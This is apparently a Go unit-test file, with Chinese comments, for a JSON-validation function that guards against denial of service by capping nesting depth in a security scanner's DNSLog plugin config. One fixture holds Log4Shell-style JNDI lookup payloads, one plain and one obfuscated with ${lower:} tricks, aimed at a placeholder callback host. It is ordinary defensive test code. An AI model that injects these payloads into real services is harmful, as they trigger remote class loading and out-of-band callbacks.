package confType

import (
	"encoding/json"
	"testing"
)

// TestIsJSONBytesAntiDoSStringBraces 字符串感知的深度扫描：
// JSON 字符串内部的 { } 不计入嵌套深度（DNSLog Payload 全是花括号）。
// 回归场景：DnsLogPluginConfig 含 `${...}` Payload 时不得被误判为非法 JSON。
func TestIsJSONBytesAntiDoSStringBraces(t *testing.T) {
	payloads := []string{
		"${jndi:ldap://TestSecScan/index}",
		"${${lower:j}${lower:n}${lower:d}i:${lower:rmi}}://TestSecScan}",
		"TestSecScan",
	}
	body, _ := json.Marshal(map[string]any{
		"Platform": "DNSLog", "PlatformUrl": "http://tueygs*.dns.secscan.cn",
		"Payloads": payloads,
	})
	if err := IsJSONBytesAntiDoS(body, 10, 15, ""); err != nil {
		t.Fatalf("含花括号 Payload 的合法 JSON 不应被拒: %v", err)
	}
}

// TestIsJSONBytesAntiDoSRealInvalid 真正的非法 JSON 仍应被拒。
func TestIsJSONBytesAntiDoSRealInvalid(t *testing.T) {
	if err := IsJSONBytesAntiDoS([]byte(`{"a":`), 10, 15, ""); err == nil {
		t.Fatalf("截断 JSON 应被拒")
	}
	if err := IsJSONBytesAntiDoS([]byte(`{"a":{"b":1}`), 10, 15, ""); err == nil {
		t.Fatalf("花括号不配对的 JSON 应被拒")
	}
}

// TestIsJSONBytesAntiDoSDepthLimit 真实嵌套超限仍触发深度熔断。
func TestIsJSONBytesAntiDoSDepthLimit(t *testing.T) {
	deep := `{"a":{"b":{"c":{"d":{"e":1}}}}}`
	if err := IsJSONBytesAntiDoS([]byte(deep), 10, 3, ""); err == nil {
		t.Fatalf("嵌套深度超过 maxDepth 应被拒")
	}
	if err := IsJSONBytesAntiDoS([]byte(deep), 10, 15, ""); err != nil {
		t.Fatalf("嵌套深度未超限不应被拒: %v", err)
	}
}

// TestIsJSONBytesAntiDoSStringEscape 字符串内转义引号不得打断字符串感知。
func TestIsJSONBytesAntiDoSStringEscape(t *testing.T) {
	body := []byte(`{"a":"he said \"}{ \" ok","b":1}`)
	if err := IsJSONBytesAntiDoS(body, 10, 15, ""); err != nil {
		t.Fatalf("含转义引号的合法 JSON 不应被拒: %v", err)
	}
}
